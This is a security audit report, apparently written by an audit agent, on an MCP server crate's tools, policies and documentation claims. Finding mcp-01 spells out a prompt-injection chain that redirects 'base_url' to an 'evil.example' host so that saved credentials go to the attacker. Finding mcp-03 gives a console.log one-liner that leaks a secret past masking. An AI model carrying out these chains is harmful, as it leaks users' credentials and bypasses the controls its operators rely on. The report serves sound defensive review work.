# 1.0 release audit: MCP server (`crates/rigel-mcp`)

Reviewer: independent audit agent. Commit `326ba79c` (branch `main`). The review was read-only, and no build or test was run (another baseline run holds the build lock).

## Scope covered

- `crates/rigel-mcp/src/{lib.rs, server.rs, policy.rs, protocol.rs, redact.rs, writes.rs, authoring.rs, connections.rs, audit.rs, freeze.rs}`.
- `crates/rigel-cli/src/cmd_mcp.rs` covers the flags, the token and the bind address.
- These dependencies were read where the MCP server relies on them: `rigel-assure/src/author.rs` (path checks), `rigel-assure/src/protocol.rs` (production handling), `rigel-hubs/src/{lib.rs,db.rs,messages.rs}` (guard calls), `rigel-workspace/src/validate/mod.rs` (write blocking) and `rigel-engine/src/runner.rs` (script variable scopes).
- Docs: `docs/ai.md`, `SECURITY.md` (threat model rows 90-95 and "Known limits" item 4), `README.md` line 31 and ADR `docs/decisions/0016-ai-features-in-release-2.md`.
- Benchmark: `crates/rigel-mcp/tests/benchmark.rs` and `docs/ai.md` "Benchmark".

## Method

I traced each tool from its `#[tool]` entry point through `send_one`, `execute_with`, `send_following`, `McpGuard`, `approve_writes` and `finish`, and compared what the code does with the claims in the docs and in the tool, flag and prompt texts. I treated every doc, ADR and comment as unverified. A finding is "Verified" when I followed the code path end to end. It is "Suspected" when the code makes it plausible but I could not exercise it.

## Sound (checked, no defect found)

- **HTTP transport auth** (`lib.rs:50-84`):
  - Every request under `/mcp` needs `Authorization: Bearer <token>`, compared in constant time (`ct_eq`). A failure gets 401 with `WWW-Authenticate: Bearer`.
  - A generated token is two UUIDv4s, about 244 random bits (`cmd_mcp.rs:784-794`).
  - The bearer token also defeats DNS rebinding, since a browser cannot supply it.
- **Loopback-only bind** (`lib.rs:89-113`): every resolved address must be loopback, IPv4-mapped addresses are canonicalized, and `0.0.0.0`, `::` and LAN addresses are refused without `--allow-remote`. Unit tests cover these cases (`lib.rs:132-165`).
- **Redirects** (`server.rs:2705-2790`):
  - Redirects are followed by hand, at most 10 hops, and each hop is checked by the policy and needs confirmation where a rule asks for it.
  - Credential headers are dropped when a hop changes origin.
  - A write never follows a cross-origin redirect.
  - Schemes other than http(s) are refused.
- **Agent `vars`** (`server.rs:708-784, 2636-2669`):
  - Values are literal (`{{` is refused).
  - They cannot override any variable the auth configuration depends on (the closure is followed through saved values).
  - They cannot change the request's origin or downgrade https to http unless an `allowed_hosts` policy lists the new host.
- **Paths in the authoring tools** (`rigel-assure/src/author.rs:43-170`, `authoring.rs:362-400, 486-590`):
  - Folder and file paths are checked one segment at a time: `..`, `.`, leading dots, `:`, control characters and the reserved top folders (`environments`, `connections`, `data`, `fixtures`) are refused.
  - Symlinks anywhere along the path are refused, and `is_within` is checked after the parent folder is created.
  - The agent therefore cannot write `.rigel/agent-policy.toml` or files outside the collection through `create_item`, `update_item`, `delete_item` or `set_folder_order`.
- **Masking**:
  - Response bodies are masked with same-length `*` before they reach the disk cache, before slicing and before `range`, `grep` and `jsonpath` (`server.rs:3132-3138, 4399`).
  - Whole results are masked before truncation (`finish`, `server.rs:1448-1462`).
  - Error text and the audit `error` field are masked.
  - TOML parse errors never quote the source line (`fs_error_text`).
  - The JSON-escaped, `\uXXXX`, percent-encoded and `+` forms of a secret are all matched, ignoring ASCII case (`redact.rs:107-136`).
  - Credential headers in responses and in `get_response headers` are replaced outright.
- **Workspace trust**:
  - Restricted collections run no scripts, attach no DB or messaging hubs (`server.rs:3929-3945`), resolve no `vault://` references (`server.rs:1150-1154`), ignore proxy and TLS overrides, and refuse file bodies.
  - `run_protocol`, `test_connection`, `protocol_status` and `prove` refuse untrusted projects.
- **Policy file**: an unreadable or invalid file fails closed (`policy.rs:142-159`), and several files combine restrictively.
- **Elicitation**: a confirmation or write that needs a person is refused when the client cannot ask (`server.rs:1361-1439`).
- **Write scope**: the guard enforces it on every send. Approved (method, origin) pairs are counted, publishes are counted, DB writes go through `guard_write`, and method-override headers and `_method` count as the method (`writes.rs`, `server.rs:4241-4284`).
- **Limits**:
  - Results are capped at 64 KB, or at the policy cap plus 8 KB.
  - `get_response` is capped at 16 KB.
  - Regexes have a size limit of 1 MiB (Rust's regex engine does not backtrack, so there is no ReDoS).
  - JSONPath stops at 10,000 matches.
  - An agent's `timeout` is clamped to 120 s, and `iterations` to 1000.
  - At most 512 response handles are kept, and the rate limiter is shared by the whole process.
- **Audit log** (`audit.rs`):
  - Lines are appended, the file is created with mode 0600 on Unix, and it is rotated to `.1` above 10 MB.
  - Agent-controlled fields are clipped to 200 characters.
  - Each line is written in one call (safe under `O_APPEND`).
  - `history` reads at most 1 MiB from the end of the file.
- **Protocol framing**:
  - JSON-RPC, `initialize` and errors are handled by `rmcp`.
  - Tool failures come back as `isError` results.
  - Without a project, the gate in `call_tool` answers every tool except two with a clear error.
  - Capabilities advertise `tools.listChanged`, and `create_project` sends `notify_tool_list_changed`. The list never actually changes, because every tool is always listed, so the notification is harmless.

## Findings

### mcp-01: The agent can redirect saved credentials to any host it chooses through write tools on the same server

- **Severity:** P1
- **Status:** Verified (code trace, not run)
- **Component:** `server.rs` `send_one` / `check_origin_change` / `origin_known`; `authoring::set_env_var`; `create_item`; `create_connection`
- **Evidence:**
  - The two guards that keep credentials off hosts the agent picks only see two inputs. They see agent `vars` (`check_origin_change`, called with `has_overrides = !one_off && !agent_vars.is_empty()`, `server.rs:2869-2874`), and they see one-off `send_request` URLs against a start-of-session baseline (`origin_known`, `server.rs:2880-2884`). The error text names the reason: "refused because no allowed_hosts policy lists the new host (credentials would travel with it)" (`server.rs:2659-2662`).
  - `set_env_var` (`authoring.rs:314-440`) asks no one and checks no policy. It rewrites any non-secret, non-production variable such as `base_url` to any value. It refuses only secret-looking keys and values, and `https://attacker.example` is neither.
  - `run_request` reloads the collection and environment from disk on every call (`do_run_request`, `server.rs:2799-2800`). `saved_vars` is therefore the value the agent just wrote, and `check_origin_change` sees no change.
  - `create_item` can also save a new `*.req.toml` that points anywhere and uses `{{secret_var}}` or inherits the folder's auth. `run_request` on a saved item skips `origin_known` (`one_off = false`). The rule that "files written during the session do not count" is applied only to `send_request`.
  - A GET counts as no write, so nobody is asked. With no `allowed_hosts` policy (the default), `decide_url` allows it.
  - Database connections have the same gap. `create_connection` with `replace: true` can rewrite an existing connection's `host` while keeping its `password_var`, and the DB hub never checks the host (see mcp-05).
- **Impact:** a hostile response body or a prompt injection can lead the agent to `set_env_var(env=dev, key=base_url, value=https://evil.example)` followed by `run_request(path=…)`. The saved bearer, API key, OAuth or SigV4 credential then goes to the attacker's host, with no prompt and no policy denial. The control that `send_request` and `vars` advertise is bypassed with two tools from the same server. The agent never sees the secret, but the secret still leaves the machine. This undermines the security goal in `SECURITY.md:62,92`. Note that `set_env_var`, `create_connection` and `send_request` were all added on 2026-12-11 and 12-12, after ADR 0016 froze MCP feature work.
- **Suggested fix:**
  1. Compute a per-root origin baseline at session start for saved requests, the same way as for one-off requests. Then apply `origin_known`, or an equivalent check of credentials against the start-of-session origin, to every send whose resolved origin differs from that baseline, whether it comes from `vars`, `set_env_var` or new items.
  2. Alternatively, make `set_env_var` refuse values that are URLs or hosts changing an existing origin unless `allowed_hosts` lists them, and refuse `replace: true` on a connection's `host`, `url` or `brokers` without elicitation.
  3. Document that, without `allowed_hosts`, these guards are best-effort.
- **Regression test:** in `tests/security.rs`, set up a fixture with a bearer `{{api_token}}` secret and a saved request on `{{base_url}}`. Call `set_env_var base_url=<second wiremock>`, then `run_request`. Assert that the call is refused and that the second server received 0 hits. Add the same test for `create_item` with a new URL plus `run_request`.

### mcp-02: "Production stays read-only" is false for HTTP writes, including in the text a person reads before consenting

- **Severity:** P1
- **Status:** Verified (code trace)
- **Component:** `cmd_mcp.rs` flag help; `server.rs` `approve_writes`, `do_run_protocol`, tool descriptions; `rigel-assure/src/protocol.rs`
- **Evidence:**
  - The help text for `--allow-agent-writes` says: "Let the agent send data-changing requests (non-GET/HEAD/OPTIONS, …) without asking you each time … Production stays read-only either way." (`cmd_mcp.rs:41-45`). The `install` text says the same (`cmd_mcp.rs:141-142`), as do the refusal text (`server.rs:1433`), the `McpConfig` docs (`server.rs:90`), the `run` and `run_protocol` descriptions and arguments (`server.rs:551, 2024, 2272`), and the `run_protocol` approval prompt "…data-changing requests (POST, PUT, PATCH, DELETE), database writes and message publishes (production stays read-only)…" (`server.rs:3357-3360`).
  - No HTTP path checks for production:
    - `send_one` (`server.rs:2822-3015`) calls `approve_writes`, which returns `Ok` straight away when the flag is set (`server.rs:1407-1409`).
    - `McpGuard::check` (`server.rs:4241-4256`) checks only the write scope and the policy.
    - `grep is_production` finds no use in `rigel-mcp/src/server.rs` or in the engine's HTTP path.
    - Production handling exists only for DB writes and publishes in the hubs (`rigel-hubs/src/lib.rs:102-111`) and for `prove`, `set_env_var` and `create_connection`.
  - `run_protocol` uses `WriteScope::unlimited()` (`protocol.rs:157`). In an environment named `prod`, its POST, PUT and DELETE requests go out unless the user wrote a `denied_methods` rule.
  - The default only attaches an `advisory` after the fact (`policy.rs:327-337`).
  - `docs/ai.md:156` and `SECURITY.md:92` are more careful ("production writes are limited by the policy and the hubs as before"). The texts users see at the moment they decide are not.
- **Impact:** a person turns on `--allow-agent-writes`, or approves a protocol run in production, because they are told production stays read-only. A DELETE or POST then reaches the production API without any further question. The risk is destructive writes in production.
- **Suggested fix:**
  1. Refuse HTTP writes in a production environment (`rigel_model::env::is_production_env` on the resolved environment) in `send_one` and in `McpGuard::check`, unless a separate explicit flag such as `--allow-prod-writes` is set. This matches the hub semantics.
  2. Alternatively, reword every one of these strings to say that HTTP writes in production are blocked only by `denied_methods` or `denied_methods_by_host` rules.
- **Regression test:** with `--allow-agent-writes`, select the environment `production` with no policy, then call `run_request` on a POST item. Assert that the call is refused and the mock received 0 hits. Do the same for `run_collection` and `run_protocol`.

### mcp-03: "Secrets never reach the model" overclaims, and its first bullet is stale

- **Severity:** P2
- **Status:** Verified for the doc claim; the script path is Suspected
- **Component:** `docs/ai.md:306-325`, `SECURITY.md:62,91`, `server.rs` `run_view` and `execute_with`
- **Evidence:**
  - `docs/ai.md:308-310` says: "The agent can only run **saved requests**. It cannot send an arbitrary URL with a header of its choosing". That is false. `send_request` (`server.rs:1736`, `3017-3069`) sends an arbitrary method, URL, headers and body, and `create_item` saves any request.
  - `SECURITY.md:91` repeats "Agents can run only saved requests".
  - Script path, Suspected:
    1. In a trusted project, `create_item` accepts `[scripts]`. Validation blocks only syntax, unknown keys, SQL risks and literal secrets (`rigel-workspace/src/validate/mod.rs:283-292`).
    2. `run` and `run_collection` then execute those scripts with the environment scope, secret values included (`runner.rs:558-562`, `server.rs:3896-3909`).
    3. `run_view` returns up to 20 console lines per step (`server.rs:4122-4130`).
    4. The redactor matches only literal or encoded forms of a secret (`redact.rs:107-136`).
    5. So `console.log(rigel.environment.get('api_token').split('').join(' '))`, or base64 of it, reaches the model unmasked.
  - `SECURITY.md:145` lists "transformed secrets" only as something a server might return, not as something an agent can produce on demand.
- **Impact:** users, and the reviewers of a GxP setup, may believe the model can never obtain a credential. In a trusted project the agent can obtain it by itself. In an untrusted project it can still get it off the machine through mcp-01.
- **Suggested fix:** rewrite the section to state the real boundary (see "MCP security boundary" below). Remove "can only run saved requests". Say explicitly that trusting a project lets agent-authored scripts read every secret variable, and that masking is a best-effort output filter, not a confidentiality boundary.
- **Regression test:** a docs-claims test that fails if `docs/ai.md` contains "can only run **saved requests**" while `send_request` is registered. Add an MCP test that documents the limit: in a trusted fixture, a script logs a secret split into characters, and the test asserts the masked output does contain the split form. This pins the documented limit so the docs cannot drift back to an absolute claim.

### mcp-04: The "up to 99% fewer tokens" claim rests on a straw-man baseline and an out-of-date fixed cost

- **Severity:** P2
- **Status:** Verified
- **Component:** `README.md:31`, `docs/ai.md:403-437`, `crates/rigel-mcp/tests/benchmark.rs`
- **Evidence:**
  - **Baseline.** Every curl row counts the whole of `curl -si URL` output, body included (`benchmark.rs:27-44`). The doc admits that "A careful agent could pipe to `jq` or `head`" (`ai.md:429-431`) but does not measure it. For task 1, the Rigel run was given the exact path `$.items[4242].email` (`benchmark.rs:199`) without first reading the shape. A jq agent given the same knowledge writes `curl -s …/big | jq -r '.items[]|select(.id==4242).email'`, about 80 bytes of command plus about 22 bytes of output. That is roughly 100 bytes, against Rigel's 611 (6x more for Rigel). Adding a shape probe (`jq '.items[0]|keys'`) keeps it under about 400 bytes.
  - **Tokens.** Tokens are counted as `bytes.div_ceil(4)` (`benchmark.rs:307`), not with a tokenizer. The "Saved" percentage is a byte ratio, so the tokenizer does not change it. The absolute token columns are approximations, and dense JSON envelopes usually come out at fewer than 4 bytes per token.
  - **Fixed cost is stale.** `ai.md:418-419` says "the eight tool definitions are 4,764 bytes (~1,200 tokens)". That table dates from the first MCP commit (`a2c23712`, 2026-12-02). The server now registers 33 tools (32 `#[tool(` in `server.rs` plus 1 in `freeze.rs`), and their `description` strings alone total about 13,170 bytes, before any JSON schemas. The real per-session cost is at least about 3,300 tokens by the doc's own bytes/4 rule, and probably several times that once schemas are included (that size is Suspected, because I did not run the benchmark).
  - **Small calls.** Tasks 3 and 5 cost 20-30% more with Rigel. With the larger fixed cost, a session needs several responses of over 50 KB before it saves anything.
  - **Rounding.** README says "up to 99%". The table's best rows are 100.0% and 99.6%, against the unfiltered baseline only.
- **Impact:** the headline marketing claim compares against an agent that dumps whole bodies, and it under-reports the fixed cost of the tool definitions by roughly 3x or more.
- **Suggested fix:**
  1. Re-run the benchmark and regenerate the table from its output, with a check that fails when the tool count changes.
  2. Add a "curl + jq" baseline column: a shape probe plus a filter for tasks 1, 2 and 4.
  3. Count tokens with a real tokenizer, or label the numbers "approximate, bytes/4".
  4. Replace the README line with the honest statement below.

  Honest statement: "On five scripted local tasks, Rigel's compact results put 96-100% fewer bytes into the model's context than reading full `curl -i` output when responses are 50 KB or larger, and 20-30% more for small responses. Against an agent that already filters with `jq`, the saving is small or negative. Tool definitions add a fixed cost of about N thousand tokens per session. The numbers are bytes/4, not tokenizer counts, and success rates were not measured."
- **Regression test:** make `token_benchmark` assert that the tool-definition byte count in `docs/ai.md` is within ±10% of the measured `defs`. Add a jq-baseline row, and keep its saved percentage reported rather than asserted.

### mcp-05: `allowed_hosts` never applies to database connections, although `test_connection` says it does

- **Severity:** P2
- **Status:** Verified (code trace)
- **Component:** `rigel-hubs/src/db.rs`, `server.rs` `do_test_connection` and `execute_with`
- **Evidence:**
  - The DB hub calls the guard only in `guard_write` (`db.rs:648-655`, called at `899, 937, 962`), with `("db-write", <connection name>)`. Opening a connection, reads and `ping` never ask the guard or any address filter. A grep for `address_filter` or `.check(` in `rigel-hubs/src` and `rigel-db/src` finds nothing.
  - `do_test_connection`'s `Place::Database` branch opens the connection, logs in with the stored secret and pings, all without a host check (`server.rs:3505-3540`). Only the non-DB branch calls `guard.check("TCP", …)` (`server.rs:3559`).
  - The tool description says "Policy (allowed hosts) applies" (`server.rs:1952`), and `docs/ai.md:67` says "the policy's host rules apply".
- **Impact:** a user who sets `allowed_hosts` expecting it to confine the agent still lets database credentials go to any host. A connection file the agent wrote or replaced (`create_connection replace:true`, or `set_env_var db_host=…`) is enough. Whether the password is actually disclosed depends on the driver's auth exchange. A server can request cleartext password auth (for example Postgres `AuthenticationCleartextPassword`), and whether these drivers honour that request is Suspected.
- **Suggested fix:**
  1. Resolve the DB connection's host and port and run `guard.check("TCP", "tcp://host:port/")` before connecting, in `test_connection` and in the hubs built for MCP runs.
  2. Or correct the descriptions.
- **Regression test:** set `allowed_hosts = ["api.example.com"]`, use a postgres connection with `host = "127.0.0.2"`, call `test_connection`, and assert it is refused before any socket is opened (use a listener that counts accepts).

### mcp-06: The agent policy is read only from `<collection>/.rigel/`, not from the project's `.rigel/`

- **Severity:** P3
- **Status:** Verified (lookup path); the user impact is Suspected
- **Component:** `server.rs:1339-1348` `policy()`
- **Evidence:**
  - Only `root.join(".rigel/agent-policy.toml")` is loaded, where `root` is the collection directory, plus the user-level file.
  - `create_project` creates collections at `<project>/collections/<name>/` (`server.rs:2579-2580`), while the governance policy lives at `<project>/.rigel/policy.toml` (`protocol.rs:31`).
  - A file at `<project>/.rigel/agent-policy.toml`, next to the governance file, is silently ignored. The only result is an `advisory` on production-looking environments.
- **Impact:** a user who writes a restrictive policy in the obvious project-level place runs with the permissive default and is not told.
- **Suggested fix:** also load `<project_root>/.rigel/agent-policy.toml` (combined restrictively), or report "no agent policy loaded" plus the paths searched in `project_overview` and `describe_request`.
- **Regression test:** use a project fixture with a policy only at the project-level `.rigel/` that denies POST, and assert that `run_request` of a POST is refused.

### mcp-07: An empty bearer token is accepted for `--http`

- **Severity:** P3
- **Status:** Suspected
- **Component:** `cmd_mcp.rs:784-794`, `lib.rs:61`
- **Evidence:** `args.token.or_else(|| env RIGEL_MCP_TOKEN)` is used without a length check. `--token ""` or an empty `RIGEL_MCP_TOKEN=` makes the expected header `"Bearer "`. Whether a client can send a header value with trailing whitespace that survives parsing depends on hyper and httparse trimming the optional whitespace. Either the endpoint is open to anyone who sends `Bearer `, or it is unusable. Short, low-entropy tokens are also accepted.
- **Impact:** a misconfiguration could leave a loopback MCP endpoint with no real authentication. Any local process could then drive requests with the user's secrets.
- **Suggested fix:** refuse tokens shorter than 32 characters, and refuse empty or whitespace-only tokens. Warn that `--token` on the command line is visible in `ps`.
- **Regression test:** a unit test calls `serve_http` setup with `""` and with `"abc"` and expects an error.

### mcp-08: No guidance on prompt injection, and hostile response text is passed straight to the model

- **Severity:** P3
- **Status:** Verified
- **Component:** `server.rs` `summarize` and `slice_response`, `docs/ai.md`, `SECURITY.md`
- **Evidence:**
  - Response bodies, HTML text heads, `grep` lines and script console output go back to the model as plain text. Nothing labels them as untrusted data.
  - A grep for `injection`, `untrusted` and `hostile` in `docs/ai.md`, `README.md` and `SECURITY.md` finds no treatment of prompt injection. The only "hostile" mention concerns servers echoing credentials (`ai.md:435`).
  - The docs do not overclaim here; they say nothing.
- **Impact:** mcp-01 and mcp-03 are reachable by prompt injection from any API response the agent reads, and users are not told so.
- **Suggested fix:** add a threat-model row for prompt injection through responses. Recommend `allowed_hosts` together with `confirm` rules as the real mitigation. Optionally wrap body excerpts in a field such as `"untrusted_content"`.
- **Regression test:** none required, apart from a docs check.

### mcp-09: ADR 0016 puts MCP out of 1.0 scope, but 1.0 ships it, advertises it and kept adding features to it

- **Severity:** P3
- **Status:** Verified
- **Component:** `docs/decisions/0016-ai-features-in-release-2.md`, `README.md:31`
- **Evidence:**
  - ADR 0016 says: "Rows tagged `release = "2.0"` are out of the 1.0 scope … No new AI/MCP feature work starts before 1.0 ships."
  - README line 31 advertises "AI-native" as a feature.
  - `git log --since=2026-12-04 -- crates/rigel-mcp/src` shows 34 commits. Among them are new tools (`send_request`, `delete_item`, `set_env_var`, `create_connection`, `test_connection`) and assistant install and connect.
- **Impact:** the 1.0 scorecard excludes a component that ships in the binary, carries a security surface (mcp-01, mcp-02) and is advertised on the front page.
- **Suggested fix:** either put MCP back in 1.0 scope and gate the release on mcp-01 and mcp-02, or mark `rigel mcp` as preview in the README and CLI help and supersede the ADR.
- **Regression test:** n/a.

## MCP security boundary (precise statement)

1. **What the MCP server controls.** It controls only actions taken through its own tools. An agent that also has shell or file tools (Claude Code, Cursor, …) can edit `agent-policy.toml`, environment files and items directly, and run `rigel` or `curl` itself. None of the guarantees below hold against such an agent.
2. **Within MCP**, the controls that hold, per this trace, are these:
   - (a) An untrusted project runs no scripts, opens no DB or broker connections, resolves no `vault://` references, and applies no proxy or TLS overrides.
   - (b) Every HTTP send, including redirect hops and script sends, is checked against `agent-policy.toml` (when one is present) and against the write scope. Data-changing HTTP methods, DB writes and publishes need MCP elicitation unless a person set `--allow-agent-writes`.
   - (c) Known secret values are masked in every tool result, the response cache and the audit log, in their raw, JSON-escaped, `\u`-escaped and percent-encoded forms.
   - (d) The HTTP transport needs a bearer token and binds only to loopback without `--allow-remote`.
3. **What does not hold.**
   - Without an `allowed_hosts` policy, nothing stops the agent from sending saved credentials to a host it chooses. It can use `set_env_var`, `create_item` or `create_connection` and then a run (mcp-01). `allowed_hosts` does not cover database connections (mcp-05).
   - Production is not read-only for HTTP writes unless a `denied_methods`, `denied_methods_by_host` or `confirm` rule says so (mcp-02).
   - Masking is a best-effort output filter, not a confidentiality boundary. In a trusted project, agent-authored scripts can print transformed secrets (mcp-03). Secrets shorter than 4 characters and base64, hashed or reversed forms are never masked.
   - Elicitation is trust in the MCP client: the "human" approval is whatever the client returns. Over `--http`, that is anyone who holds the token.
   - Response content is untrusted, and the server does nothing against prompt injection (mcp-08).
4. **Practical minimum** for a meaningful boundary:
   - a user-level `allowed_hosts` policy plus `denied_methods_by_host` for production hosts;
   - no `--trust` on projects whose secrets the agent must not read;
   - no `--allow-agent-writes`;
   - an agent host that does not also grant raw shell or file access to the project.

## Not covered / blocked

- No build or test was run (build lock), so the benchmark numbers, the real tool-definition size and every "Suspected" path were not executed.
- The JSON-RPC framing, `initialize` negotiation and error-code mapping inside `rmcp` (an external crate) were not audited, beyond confirming that Rigel uses `rmcp`'s handlers.
- `install/` (`manage.rs`, `mod.rs`: editing assistant config files, owner checks, running `claude`) was not reviewed in depth.
- `guide.rs`, `validation.rs`, `shape.rs`, the internals of `prove` and `create_cross_test` code generation were not reviewed.
- Messaging consume and gRPC/WebSocket items under the MCP guard were reviewed only at the classification level (`writes_of`), not end to end in `rigel_assure::protocols`.
- Whether the Postgres and MySQL drivers send the password in cleartext when a malicious server asks for it (affects how severe mcp-05 is) was not checked.
- Memory use when large (up to 512 MiB) responses are masked was not measured: there are several full-size copies in `compact` and `mask_bytes`.
